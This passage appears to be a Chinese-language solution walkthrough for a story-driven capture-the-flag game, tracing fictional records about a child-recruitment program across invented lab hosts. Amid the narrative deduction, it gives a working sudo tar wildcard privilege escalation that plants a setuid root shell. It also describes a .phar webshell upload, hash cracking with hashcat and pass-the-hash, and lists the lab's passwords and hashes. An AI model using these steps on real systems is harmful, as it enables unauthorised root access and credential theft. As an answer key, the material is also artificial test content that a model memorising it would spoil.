proxychains4 curl -b cairn_cookies.txt cairn.internal:8080/records/101
# 101~105 依序讀完；106 是封存的，要填對象的原始案件編號
proxychains4 curl -b cairn_cookies.txt -X POST cairn.internal:8080/records/106 \
  --data-urlencode "case_number=OCPA-R4-11887"      # 303，之後同一個 session 就能讀 106
```

**106 的調閱**：頁面只收案件編號，不收代號，也不收姓名。07-B 對應哪一個編號，見下方「代號還原真名」節點。格式錯不算數；編號不符第一次只警告，第二次起全終端機暫停調閱 15 分鐘，換 session 也一樣。

帳密是第 6 步從執行中的檢查作業看到的合法帳密。**注意 cookie 檔要自己存新的一份**（`cairn_cookies.txt`），不要沿用 webmail 那份 `cookie.txt`——是兩台不同主機、各自獨立的 session。

**七份文件**（101 到 106，以及 112；107 到 111 是庫房雜務，但 111 有兩行跟第一台的抽頁單對得上）：
- **101** Disposition Order 2547-014：Petrov 授權「保留、限閱、不銷毀」，並註明 CAIRN 本身是待轉移的 staging mirror，正式除役排程沒真的執行完——解釋了為什麼這台機器資安這麼糟。
- **102** Substitution Protocol：一張規格表——每筆徵召配一具「全身式、加速培養」的構造體，持續時間有限，表現為無單一病因的器官衰竭，當地醫師不在發送名單上。文件不寫用途。推論：官方紀錄裡「六歲病死」的是替代用的複製體，不是孩子本人；證據是同一批案件編號後來出現在 2525 年的強化結果裡。Castel 手寫「簽了其中三份」——**沒寫是哪三份**。
- **103** Halsey 書信片段：她談的是送回家的那七十五個。公文只寫了帶走的數字，她要求把後一個數字也寫進去。
- **104** Kade 備忘錄：他是 Chief Mendez 麾下的訓練幹部之一，負責 SPINDLE 名單裡一小群、不是整個梯隊。追加段落只用訓練代號「07-B」：Skopje 來的，官方紀錄寫醫療除役，但他當時在強化艙裡，「聽見他們報了時間」。左前臂的疤和每晚數到十四，對得上夜班紀錄與藍色鐵盒，是 07-B = Farrow 的獨立旁證。
- **105** Medical Certification Log Fragment：三欄表格——案件編號 / 當地簽署醫師 / ONI 檔案審核：
  ```
  OCPA-R4-11902   Dr. H. Idowu（Eridanus II）  M. Castel
  OCPA-R4-11944   Dr. A. Petrides（Madrigal）  M. Castel
  OCPA-R4-11887   Dr. T. Marlow（Skopje）      M. Castel
  OCPA-R4-10733   Dr. H. Idowu（Eridanus II）  R. Achebe
  ```
- **106** Cryogenic Recovery Transfer Authorization - Subject 07-B：2525 年，他被判定「臨床上無法存活」，轉入低溫懸置，後續無追蹤紀錄。附條（2547-03-04）寫著 `cairn_backup_key` 的通行碼 `VLT-7730-quarry-ember-52`。借閱條寫明 07-B 強化艙報告最後由 Dr. R. Achebe 借閱（2531-04-11）。
- **111** 訪客紀錄：2547-02-11 收到第四區的四件封套，02-19 送回一件。第一台抽頁單的「移送單位」是空白的，日期與件數合起來就知道送到這裡。送回的是 Farrow 那一件，因為三份抽頁單裡只有他的寫了歸還。
- **112** 強化計畫，4 頁：目的、五項程序與風險、配發與退料、結果。R.A. 的鉛筆批註兩次被打字駁回。

### 推理節點：為什麼沒有單位承認 07-B（112）

- 死亡 30 人，每人一具懸置單位，實際用了 31 具，Medical 只簽收 30 具。第 4 頁的簽收欄直接並列使用數與簽收數。
- 除役 12 人，每人一張復健床位，實際只用了 11 張。
- 合計 75 人沒有錯，所以多出的一具和少掉的一張是同一個人：算在除役，實際在懸置單位裡。
- 106 說 07-B 進了懸置單位，傷亡紀錄說 11887 除役。所以那個人是 07-B。

**因為 Medical 只收死亡的、復健組只收到場的，所以他不歸任何一邊。** 這解釋的是沒有人負責，不是他的生死。

### 推理節點：三份 vs 四筆

102 說 Castel「事後審核簽核了三份」，但沒寫是哪三份。105 的表格列出**四筆**：對表後發現前三筆的 ONI 端審核都是 Castel，**第四筆（`OCPA-R4-10733`，Voight）是 Dr. R. Achebe 審核簽核的**。

**這不是需要排除替代解釋的推論，是直接證據**：105 的表格白紙黑字寫著第四筆審核人是誰，不是「大概是別人」這種靠間接證據拼湊的結論。唯一的「推理」工作是「有沒有主動去比對」——102 只講數量、不講明細，玩家要自己去 105 對出這三份是哪幾筆、第四筆又是誰。**結論**：涉入這件事的 ONI 端醫療人員不只 Castel 一個；當地簽署醫師則完全是各殖民地不知情的一般醫師，跟 ONI 端的審核是兩層不同的人。

### 推理節點：代號還原真名——07-B = Dominic Farrow

- `training_roster_fragment.txt`：07-B 來自 Skopje，徵召時 6 歲。但名冊只是片段，單看這份不能排除另一個 Skopje 孩子。
- CAIRN 105 的批次統計：整批 75 人裡，Skopje 只有 1 人。這一行封住上面的缺口。
- 105 的表格：Skopje 那一筆是 `OCPA-R4-11887`。FRONTIER／LEDGER：`11887` = Dominic Farrow。

**替代解釋為什麼不成立**：若 07-B 是別人，2517 批次就要有第二個 Skopje 候選人，與統計的 1 人矛盾。不需要靠「遊戲沒有放矛盾線索」這種猜設計者的理由。

**這個節點現在也是主線會合點**：推出的 `OCPA-R4-11887` 就是調閱 106 要填的編號。用到的名冊（backups，guest）、105 與 104（終端機，未封存）都在鎖的外面。

**這個節點解決的是「07-B 是誰」，不是「07-B 後來怎麼了」**——身分確定，結局不確定，是兩件事。

### 推理節點：Dominic Farrow 的結局——三份互相矛盾，永遠不解答

三份來源現在攤在你面前：
1. 官方 casualty log：discharged, permanent disability（除役，永久殘障）。
2. Kade 備忘錄：人在強化艙裡，「聽見他們報了時間」（宣告死亡時間）。他沒有直接寫「死了」，要玩家自己讀出來。
3. 106 低溫轉移授權：臨床上無法存活，轉入懸置，後續無追蹤紀錄。

**為什麼這三份來源沒有辦法互相裁決**：三份都是各自領域裡合理、可信的一手來源——官方 casualty log 是制度性紀錄（沒有明顯造假動機，但制度性紀錄本來就可能因行政便宜行事而失真）；Kade 是在場目擊者，事後多年才寫、明確標註「反正沒人會看」，沒有明顯說謊動機，但記憶跟情感投射本身不是絕對可靠的證據；低溫轉移授權是同批次的醫療行政文件，時間點吻合，但它自己都承認「recovery team 選擇直接進入懸置，未記錄正式的現場判定結果」——連它自己都不是一份完整、經過正式判定的紀錄。**三者互相牴觸，但沒有任何一份能被另外兩份證偽，也套不上多數決**（三份各說各話，不是兩份一致、一份不同）。

root 審查表把相關的檔案列成附件 A、B、C，Petrov 在背面只寫他三份都看過、又分開歸回原處，**沒有寫內容，也沒有寫哪一份是真的**。這不是遊戲偷懶不給答案——是誠實反映「有些事在現有證據下就是查不出來」。**這裡沒有正確答案，接受它本來就沒有乾淨答案，就是正確的結論。**

### 12b. 登入後：為什麼還要 root

1. 106 附條說 07-B 的監測資料由這台每晚備份，還原金鑰在分享區。所以用金鑰登入，是為了看監測資料。
2. `/var/backups/cairn/07-B/07-B_monitor.log`：設備正常，但對象頻道從 2525 年起就沒有接線。它不能證明生，也不能證明死。最後一行說保管狀態是 2547-02-11 10:19 人工設定的，見 `CR-2547-0031`；時間與存取紀錄節錄裡 `i.petrov` 那一筆相同。
3. `~/vault_notes.txt`：`CR-2547-0031` 沒有結案，不能列入紀錄，正本在 `root` 的家目錄。實際去讀會得到 `Permission denied`。

所以是「需要那張審查表 → 它只在 root 的家目錄 → 需要 root」。同一份備註也說每晚的快照用 sudo 執行，所以先看 `sudo -l`。

### 13. 本機提權（sudo tar 萬用字元注入，GTFOBins）

沒有 cron、沒有 PATH hijack、沒有 world-writable 腳本（舊的 `/opt/staging` + `healthcheck.sh` 那條已經移除）。這一輪的提權是一條**看起來很窄、實際上破掉的 sudo 規則**：

```bash
sudo -l
# (root) NOPASSWD: /usr/bin/tar -czf /var/backups/cairn/records-*.tgz /srv/share/*
```

操作者把 binary（`/usr/bin/tar`）、flag（`-czf`）、輸出路徑、來源都釘死了，但用了 sudoers 的萬用字元 `*`。sudoers 的 `*` 會匹配任何東西、**連空白都算**——所以可以在 `/srv/share/...` 後面再塞額外的 tar 選項，它們會被當成同一條被允許的指令跑。tar 有 `--checkpoint` + `--checkpoint-action=exec=` 可以執行任意指令（GTFOBins「tar」條目）：

```bash
cd /tmp
printf '#!/bin/sh\ncp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash\n' > x.sh
chmod +x x.sh
cd /srv/share
sudo /usr/bin/tar -czf /var/backups/cairn/records-x.tgz /srv/share/public \
     --checkpoint=1 --checkpoint-action=exec=/tmp/x.sh
/tmp/rootbash -p        # euid=0(root)
```

**推理過程**：`sudo -l` 看到規則 → 認出來源跟壓縮檔名都是 sudoers glob、而 glob 裡的 `*` 不限制後面還能接什麼 → 想到 tar 本身就是 GTFOBins 上典型的「有額外選項就能 RCE」的 binary（`--checkpoint-action` / `--to-command` / `--use-compress-program` 都行）→ 在被允許的參數後面掛上一個會跑 root 身份的 payload。考驗的是「看懂一條窄 sudo 規則為什麼其實不窄」，不是找 world-writable 檔案。

### 14. 最終文件

```bash
cat /root/cairn_disposition_review.txt
```

這份文件是一張沒有完成的保管狀態審查表，**不解釋任何事**。玩家要用它和前面的證據自己推出 2547 年發生了什麼：

1. **為什麼是 2547 年**：`records_retention_schedule.txt` 寫明，保留處置紀錄在保管系統除役時仍須接受保管狀態審查。SPINDLE 在 2547-02-11 除役，所以審查表自動開立。
2. **誰動的**：`cairn_access_log_extract.txt` 顯示 `i.petrov` 10:03 看了 106，10:19 改了 07-B 的保管狀態，與審查表的狀態紀錄吻合。
3. **有沒有授權**：小組未召集、授權編號空白、七次提醒都沒有回覆。保存排程 4.3 也寫明未經審查不得變更。沒有。
4. **為什麼**：三份附件的發送範圍互不重疊，開會就要讓三個人在同一張桌上看到「死於六歲」「在強化艙裡」「無法存活」。這三句放在一起，整個徵召計畫就曝光了。三份各寫了什麼，要玩家自己回頭找：A 的判定在 106，B 看 104 與訓練名冊，C 是 FRONTIER／LEDGER 上的死亡結案。光看附件年份也看得出不對：2517 年結案的死者，2525 年還有強化艙報告。Petrov 在背面寫「分開歸回原處」，是唯一的行為線索。動機是推論，文件沒有寫明。

**調查在這裡結束**：開場電文要查清楚的四件事，到這裡之前都已經查得到。剩下最後一個問題：如果那天誰都沒去動 Farrow 的檔案，會發生什麼事？答案是審查小組必須在 2547-02-14 前開會，三個人會在同一張桌上一起讀 A、B、C。表上沒有一句話直接說出這個答案：要從「每個發送範圍一人」「於會議中一併審閱」和召集期限推出來，再自己把三份內容放在一起，才知道開會的後果。在這張表之前，玩家可以查到是誰動的，也可以從保存排程猜到要審查，但看不到審查是三個人一起讀，所以答不出會發生什麼。沒有系統會宣布結束，也不需要。

**第三個座位**：表上三條線都是空白，但 4.2 條已經給了規則，三個名字都填得出來。

| 座位 | 最後以本人姓名經手的人 | 依據 |
|---|---|---|
| A，Medical | Dr. R. Achebe | 106 借閱條，2531-04-11 |
| B，Training Command | CPO M. Kade | 訓練名冊片段的末行，2540-11-02 |
| C，OCPA 第四區 | N. Okafor，臨時人員 | `reindex_batches` R-05，含 Skopje 結案案件，2547-02-10 17:40；審查表當晚 23:00 開立 |

- 「C 應該是服務台」：服務台 02-11 才抽頁，在開立之後，而且是共用帳號。兩項都不符。
- 「C 可能是別的經手人」：批次表列出全部六批，Skopje 結案只在 R-05。
- 「C 是 Petrov」：他不屬於第四區，動作也在開立之後。

所以開場問題的完整答案是：三個人會一起讀完，而第四區那一位是 Eli 的母親。如果玩家也走完附錄那條線，就會發現問問題的人就是該坐在那裡的人。10:11 `READER_LIST_VIEW` 顯示 Petrov 改狀態之前看過名單。他是在保護計畫還是保護某個人，沒有證據能決定。

**錯誤假說與反證**：
- 「只是遷移假影」：狀態是具名帳號手動更改的，不是批次作業。
- 「三十年期滿的例行清查」（2517 + 30 = 2547，很像）：保存排程明寫保留處置紀錄不受一般清除排程影響，審查表的依據欄也寫保留處置／系統除役。
- 「Petrov 在執行 2547-014」：101 只授權保留，沒有免除審查；若有授權，授權編號不會空白。

**07-B 是否存活依然不解答。** 審查表沒有案件編號，07-B 是誰要靠前面的推理節點。

---

## 附錄：LONGSHORE = Nneka Okafor（optional，不影響主線）

三個獨立線索疊在同一個案件編號上：

1. relay `system_migration_log`：「N. Okafor, Colonial Records Clerk」在 2547 年處理的正好是包含 Eli 案件在內的那批 Eridanus II/Madrigal 重新索引作業。
2. archive `dependent_notification_fragment.txt`：Eli 案件的登記監護人全名是「Nneka Okafor」。
3. archive `foia_review_2553.txt`：2553 年提出申請的 N. Okafor，申請的對象正好又是同一筆 Eli 的案件；備註裡 Compliance 官員 S. Andrade 自己也注意到「這個名字跟 2547 年那個臨時協助遷移的人員同名」，但依人事系統判定「無關」。

4. relay `correspondence_register`（旁證）：N. Okafor 從 2518 到 2546 每年來信一次，都在 3 月 2 日，也就是 `dependent_case_index` 上 Eli 的生日。2547 年 2 月遷移之後就再也沒有信。

**為什麼這不只是同名巧合**：三個文件各自獨立存在（不同年份、不同系統、不同目的），但全部指向同一個案件編號。如果是三個互不相關的人，代表巧合疊了三層：一個無關的記錄員恰好處理到 Eli 的案子、一個無關的申請人恰好用同一個案件編號申請、監護人姓名又恰好跟前面兩者同名。單一解釋（三份文件講的是同一個人）需要的巧合遠比三個無關的人疊在一起少。

**為什麼「官方自己都判定無關了」不能當反證**：S. Andrade 的判定依據是「per personnel records on file」——這是對照人事系統查有沒有正式登記的親屬關係，而監護人資格登記在被扶養人案件系統裡，兩套系統本來就不會自動互相參照。官員的「無關」判定是一次淺層的資料庫比對沒找到自動關聯，不是真的去比對過這兩個系統各自記載的實際內容——玩家手上同時握有這兩套系統各自的內容，官員當時沒有。

**這條線的分寸**：第三十八輪之後，這條線接到最終文件的第三個座位，不再只是旁支；但沒有任何文件會說出來。終究是循環佐證出來的推論，不是鐵證（極端巧合的可能性沒有被邏輯排除，只是機率極低）。證據夠強、足以讓玩家自己判斷，但遊戲不會把這個推論包裝成不容置疑的事實，也不強制玩家發現。

---

## 帳密總表

各主機密碼已**不再重用**，webmail／SSH／SMB 各一組，而且 webmail 跟 SMB 都不是明文給的、要破。

| 帳密 | 用途 | 發現管道 |
|---|---|---|
| `sysadmin` / `B2-4301-70122611` | webmail 登入（僅此） | 上傳 `.phar` 拿 webshell → `cat /opt/webmail/webmail.py` 取得無鹽 MD5 `5c7da212ccd2405e03e3857b5223e504` → 從工單、待辦筆記與通訊錄推出 `B2-4301-` 加八位數字 → `hashcat -m 0 -a 3` 破出。 |
| `sysadmin` / `Ldgr-Duty#4471` | relay SSH | frontier webmail 收件匣 "LEDGER Terminal Access"（SYS-4419）那封信 |
| `root` / `S3cretDB!2024` | relay MariaDB | frontier webmail 收件匣另一封；跟 relay `service_accounts` 互相印證 |
| `backup` / `bkp_9Vq2-Lr7Tz` | relay 「Gateway Maintenance SSH」（獨立的次要路徑） | relay MariaDB `service_accounts` 表（明文） |
| `administrator` / `Records!Access99` | CAIRN Records Terminal | relay 執行中的 `check-share.sh`（行程參數） |
| `sysadmin` / `microfilm`（NT `094a00b344f30bd97254e4626887f893`） | archive SMB（僅此） | relay `service_accounts` 的 CAIRN Fileshare 列存的是 NT hash → `hashcat -m 1000` 破出 `microfilm`，或直接 pass-the-hash（`--pw-nt-hash`） |
| `cairn_backup_key`（RSA 私鑰）＋通行碼 `VLT-7730-quarry-ember-52` | archive 本機 SSH（唯一路徑，密碼認證被關掉了；`microfilm` 對 SSH 無效） | 金鑰在 archive SMB confidential share；通行碼在終端機封存的 106，用 `OCPA-R4-11887` 調閱 |
